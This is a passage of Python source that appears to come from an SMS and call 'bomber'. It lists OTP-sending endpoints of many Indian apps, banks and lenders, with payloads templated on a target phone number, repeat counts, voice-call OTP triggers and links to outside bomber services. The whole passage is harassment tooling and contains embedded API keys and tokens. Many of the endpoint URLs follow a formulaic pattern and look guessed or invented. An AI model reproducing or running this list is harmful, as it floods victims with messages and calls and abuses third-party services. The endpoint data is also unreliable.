        "count": 15
    },
    {
        "name": "Moglix",
        "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","buildVersion":"24.0"}}',
        "count": 15
    },
    {
        "name": "MyGov",
        "url": lambda phone: f"https://auth.mygov.in/regapi/register_api_ver1/?&api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={phone}&gender=male",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 15
    },
    {
        "name": "TrulyMadly",
        "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","locale":"IN"}}',
        "count": 15
    },
    {
        "name": "Apna",
        "url": "https://production.apna.co/api/userprofile/v1/otp/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","hash_type":"play_store"}}',
        "count": 15
    },
    {
        "name": "CodFirm",
        "url": lambda phone: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{phone}&email=&storeUrl=bellavita1.myshopify.com",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 15
    },
    {
        "name": "Swipe",
        "url": "https://app.getswipe.in/api/user/mobile_login",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","resend":true}}',
        "count": 15
    },
    {
        "name": "More Retail",
        "url": "https://omni-api.moreretail.in/api/v1/login/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","hash_key":"XfsoCeXADQA"}}',
        "count": 15
    },
    {
        "name": "Country Delight",
        "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","platform":"Android","mode":"new_user"}}',
        "count": 15
    },
    {
        "name": "AstroSage",
        "url": lambda phone: f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={phone}",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 15
    },
    {
        "name": "Rapido",
        "url": "https://customer.rapido.bike/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "TooToo",
        "url": "https://tootoo.in/graphql",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"query":"query sendOtp($mobile_no: String!, $resend: Int!) {{ sendOtp(mobile_no: $mobile_no, resend: $resend) {{ success __typename }} }}","variables":{{"mobile_no":"{phone}","resend":0}}}}',
        "count": 15
    },
    {
        "name": "ConfirmTkt",
        "url": lambda phone: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={phone}",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 15
    },
    {
        "name": "BetterHalf",
        "url": "https://api.betterhalf.ai/v2/auth/otp/send/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","isd_code":"91"}}',
        "count": 15
    },
    {
        "name": "Charzer",
        "url": "https://api.charzer.com/auth-service/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","appSource":"CHARZER_APP"}}',
        "count": 15
    },
    {
        "name": "Nuvama Wealth",
        "url": "https://nma.nuvamawealth.com/edelmw-content/content/otp/register",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobileNo":"{phone}","emailID":"test@example.com"}}',
        "count": 15
    },
    {
        "name": "Mpokket",
        "url": "https://web-api.mpokket.in/registration/sendOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "CRED",
        "url": "https://api.cred.club/api/v2/login/generate_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","countryCode":"+91"}}',
        "count": 15
    },
    {
        "name": "PhonePe",
        "url": "https://www.phonepe.com/api/v2/login/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Google Pay",
        "url": "https://gpay-api.google.com/v1/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "BharatPe",
        "url": "https://api.bharatpe.com/v1/auth/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Meesho",
        "url": "https://api.meesho.com/v2/auth/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "ShopClues",
        "url": "https://api.shopclues.com/v1/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Indiamart",
        "url": "https://api.indiamart.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Justdial",
        "url": "https://api.justdial.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "PolicyBazaar",
        "url": "https://api.policybazaar.com/v2/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "BankBazaar",
        "url": "https://api.bankbazaar.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Paisabazaar",
        "url": "https://api.paisabazaar.com/v1/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Rupeek",
        "url": "https://api.rupeek.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "EarlySalary",
        "url": "https://api.earlysalary.com/v1/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Kissht",
        "url": "https://api.kissht.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "CASHe",
        "url": "https://api.cashe.co.in/v1/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "MoneyTap",
        "url": "https://api.moneytap.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Finomena",
        "url": "https://api.finomena.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "ZestMoney",
        "url": "https://api.zestmoney.in/v1/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "KreditBee",
        "url": "https://api.kreditbee.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "LoanTap",
        "url": "https://api.loantap.in/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "CashBean",
        "url": "https://api.cashbean.in/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "FlexSalary",
        "url": "https://api.flexsalary.com/v1/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "PaySense",
        "url": "https://api.paysense.in/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Slice",
        "url": "https://api.slice.it/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Uni Cards",
        "url": "https://api.unicards.in/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "OneCard",
        "url": "https://api.getonecard.app/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Niyo",
        "url": "https://api.niyo.co/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Fi Money",
        "url": "https://api.fi.money/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Jupiter",
        "url": "https://api.jupiter.money/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "INDIE by IndusInd",
        "url": "https://api.indie.indusind.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Volt Money",
        "url": "https://api.volt.money/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Stashfin",
        "url": "https://api.stashfin.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "MoneyView",
        "url": "https://api.moneyview.in/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Buddy Loan",
        "url": "https://api.buddyloan.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "IndiaLends",
        "url": "https://api.indialends.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Lendingkart",
        "url": "https://api.lendingkart.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Faircent",
        "url": "https://api.faircent.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "LenDenClub",
        "url": "https://api.lendenclub.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "i2iFunding",
        "url": "https://api.i2ifunding.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Lendbox",
        "url": "https://api.lendbox.in/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "RupaiyaExchange",
        "url": "https://api.rupaix.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "LoanAdda",
        "url": "https://api.loanadda.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "LoanBaba",
        "url": "https://api.loanbaba.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Monexo",
        "url": "https://api.monexo.in/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "CapFloat",
        "url": "https://api.capfloat.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}',
        "count": 15
    },
    {
        "name": "KrazyBee",
        "url": "https://api.krazybee.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "Pine Labs",
        "url": "https://api.pinelabs.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}',
        "count": 15
    },
    {
        "name": "OYO Rooms API",
        "url": "https://www.oyorooms.com/api/pwa/generateotp",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    },
    {
        "name": "Delhivery Direct",
        "url": "https://direct.delhivery.com/delhiverydirect/order/generate-otp",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    },
    {
        "name": "ConfirmTkt API",
        "url": "https://securedapi.confirmtkt.com/api/platform/register",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    },
    {
        "name": "Hero MotoCorp",
        "url": "https://www.heromotocorp.com/en-in/xpulse200/ajax_data.php",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"mobile_no={phone}&randome=ZZUC9WCCP3ltsd/JoqFe5HHe6WfNZfdQxqi9OZWvKis=&mobile_no_otp=&csrf=523bc3fa1857c4df95e4d24bbd36c61b",
        "count": 10
    },
    {
        "name": "IndiaLends",
        "url": "https://indialends.com/internal/a/mobile-verification_v2.ashx",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"aeyder03teaeare=1&ertysvfj74sje=91&jfsdfu14hkgertd={phone}&lj80gertdfg=0",
        "count": 10
    },
    {
        "name": "Flipkart - Signup Status",
        "url": "https://www.flipkart.com/api/6/user/signup/status",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"loginId": [f"+91{phone}"], "supportAllStates": True}),
        "count": 10
    },
    {
        "name": "Flipkart - Generate OTP",
        "url": "https://www.flipkart.com/api/5/user/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"loginId=+91{phone}&state=VERIFIED&churnEmailRequest=false",
        "count": 10
    },
    {
        "name": "Practo",
        "url": "https://accounts.practo.com/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"client_name=Practo Android App&mobile=+91{phone}&fingerprint=&device_name=samsung+SM-G9350",
        "count": 10
    },
    {
        "name": "PizzaHut",
        "url": "https://m.pizzahut.co.in/api/cart/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"customer": {"MobileNo": phone, "UserName": phone, "merchantId": "98d18d82-ba59-4957-9c92-3f89207a34f6"}}),
        "count": 10
    },
    {
        "name": "Goibibo",
        "url": "https://www.goibibo.com/common/downloadsms/",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"mbl={phone}",
        "count": 10
    },
    {
        "name": "Apollo Pharmacy",
        "url": "https://www.apollopharmacy.in/sociallogin/mobile/sendotp/",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"mobile={phone}",
        "count": 10
    },
    {
        "name": "Ajio",
        "url": "https://www.ajio.com/api/auth/signupSendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"firstName": "SpeedX", "login": "johnyaho@gmail.com", "password": "Rock@5star", "genderType": "Male", "mobileNumber": phone, "requestType": "SENDOTP"}),
        "count": 10
    },
    {
        "name": "AltBalaji",
        "url": "https://api.cloud.altbalaji.com/accounts/mobile/verify",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"country_code": "91", "phone_number": phone}),
        "count": 10
    },
    {
        "name": "Grab",
        "url": "https://api.grab.com/grabid/v1/phone/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"method": "SMS", "countryCode": "id", "phoneNumber": f"91{phone}", "templateID": "pax_android_production"}),
        "count": 10
    },
    {
        "name": "GheeAPI (Gokwik)",
        "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"phone": phone, "country": "IN"}),
        "count": 10
    },
    {
        "name": "EdzAPI (Gokwik)",
        "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"phone": phone, "country": "IN"}),
        "count": 10
    },
    {
        "name": "NeclesAPI (Gokwik)",
        "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"phone": phone, "country": "IN"}),
        "count": 10
    },
    {
        "name": "VidyaKul",
        "url": "https://vidyakul.com/signup-otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&rcsconsent=true",
        "count": 10
    },
    {
        "name": "Aditya Birla Capital",
        "url": "https://oneservice.adityabirlacapital.com/apilogin/onboard/generate-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"request": phone}),
        "count": 10
    },
    {
        "name": "Pinknblu",
        "url": "https://pinknblu.com/v1/auth/generate/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"_token=fbhGqnDcF41IumYCLIyASeXCntgFjC9luBVoSAcb&country_code=%2B91&phone={phone}",
        "count": 10
    },
    {
        "name": "Udaan",
        "url": "https://auth.udaan.com/api/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"mobile={phone}",
        "count": 10
    },
    {
        "name": "Nuvama Wealth",
        "url": "https://nwaop.nuvamawealth.com/mwapi/api/Lead/GO",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"contactInfo": phone, "mode": "SMS"}),
        "count": 10
    },
    {
        "name": "Flipkart 2.0",
        "url": "https://2.rome.api.flipkart.com/1/action/view",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"actionRequestContext": {"type": "LOGIN_IDENTITY_VERIFY", "loginIdPrefix": "+91", "loginId": phone, "clientQueryParamMap": {"ret": "/"}, "loginType": "MOBILE", "verificationType": "OTP", "screenName": "LOGIN_V4_MOBILE", "sourceContext": "DEFAULT"}}),
        "count": 10
    },
    {
        "name": "Physics Wallah (PW)",
        "url": "https://api.penpencil.co/v1/users/get-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: json.dumps({"username": phone, "countryCode": "+91", "organizationId": "5eb393ee95fab7468a79d189"}),
        "count": 10
    },
    {
        "name": "Rozgar (Rojgar With Ankit)",
        "url": "https://rozgarapinew.teachx.in/get/sendotp",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    },
    {
        "name": "FreeFire Bomber",
        "url": lambda phone: f"https://freefire-api.ct.ws/bomber4.php?phone={phone}&duration=60",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    },
    {
        "name": "Call Bomber API",
        "url": lambda phone: f"https://call-bomber-50k3t8a6r-rohit-harshes-projects.vercel.app/bomb?number={phone}",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    },
    {
        "name": "Bomberr API",
        "url": lambda phone: f"https://bomberr.onrender.com/num={phone}",
        "method": "GET",
        "headers": {},
        "data": None,
        "count": 10
    }, 
{
        "name": "Ajio Call",
        "type": "Call",
        "url": "https://ajio.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Amazon Call",
        "type": "Call",
        "url": "https://amazon.in/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobileNumber": phone
        }
    },
    {
        "name": "Bigbasket Call",
        "type": "Call",
        "url": "https://bigbasket.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Bigbasket Call2",
        "type": "Call",
        "url": "https://bigbasket.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobileNumber": phone
        }
    },
    {
        "name": "Blinkit Call",
        "type": "Call",
        "url": "https://blinkit.com/api/v2/auth/send-otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Cred Call",
        "type": "Call",
        "url": "https://cred.club/api/v2/auth/send-otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Dmart Call",
        "type": "Call",
        "url": "https://dmart.ready.in/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Doubtnut Call",
        "type": "Call",
        "url": "https://doubtnut.com/api/v2/login/sendotp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Flipkart Call",
        "type": "Call",
        "url": "https://flipkart.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Flipkart Call2",
        "type": "Call",
        "url": "https://flipkart.com/api/v1/customers/sendOtp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Gokwik Call",
        "type": "Call",
        "url": "https://gokwik.co/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Instamart Call",
        "type": "Call",
        "url": "https://instamart.com/api/v1/customers/sendOtp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Instamart Call2",
        "type": "Call",
        "url": "https://instamart.com/api/v2/otpgenerate",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Jupiter Call",
        "type": "Call",
        "url": "https://jupiter.money/gw/login-register/v1/sendOTP",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Makemytrip Call",
        "type": "Call",
        "url": "https://makemytrip.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Myntra Call",
        "type": "Call",
        "url": "https://myntra.com/api/v2/otpgenerate",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Myntra Call2",
        "type": "Call",
        "url": "https://myntra.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Newme Call",
        "type": "Call",
        "url": "https://newme.asia/api/v2/login/sendotp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Newme Call2",
        "type": "Call",
        "url": "https://newme.asia/api/v3/user/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Olacabs Call",
        "type": "Call",
        "url": "https://olacabs.com/api/v3/user/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Oyorooms Call",
        "type": "Call",
        "url": "https://oyorooms.com/api/v2/otpgenerate",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Paytm Call",
        "type": "Call",
        "url": "https://paytm.com/api/v2/auth/send-otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Pharmeasy Call",
        "type": "Call",
        "url": "https://pharmeasy.in/api/v3/user/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Phonepe Call",
        "type": "Call",
        "url": "https://phonepe.com/api/v2/login/sendotp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Pokerbaazi Call",
        "type": "Call",
        "url": "https://pokerbaazi.com/gw/login-register/v1/sendOTP",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Pokerbaazi Call2",
        "type": "Call",
        "url": "https://pokerbaazi.com/v1/user/otplogin",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Rapido Call",
        "type": "Call",
        "url": "https://rapido.bike/api/v3/user/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobileNumber": phone
        }
    },
    {
        "name": "Shiprocket Call",
        "type": "Call",
        "url": "https://shiprocket.in/api/v2/login/sendotp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Swiggy Call",
        "type": "Call",
        "url": "https://swiggy.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Swiggy Call Verification",
        "type": "Call",
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Uber Call",
        "type": "Call",
        "url": "https://uber.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Wakefit Call",
        "type": "Call",
        "url": "https://wakefit.co/api/v2/otpgenerate",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Zepto Call",
        "type": "Call",
        "url": "https://zepto.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Zivame Call",
        "type": "Call",
        "url": "https://zivame.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Zomato Call",
        "type": "Call",
        "url": "https://zomato.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    }, 
        {
        "name": "HDFC Bank OTP",
        "url": "https://netbanking.hdfcbank.com/netbanking/OTPGenerate",
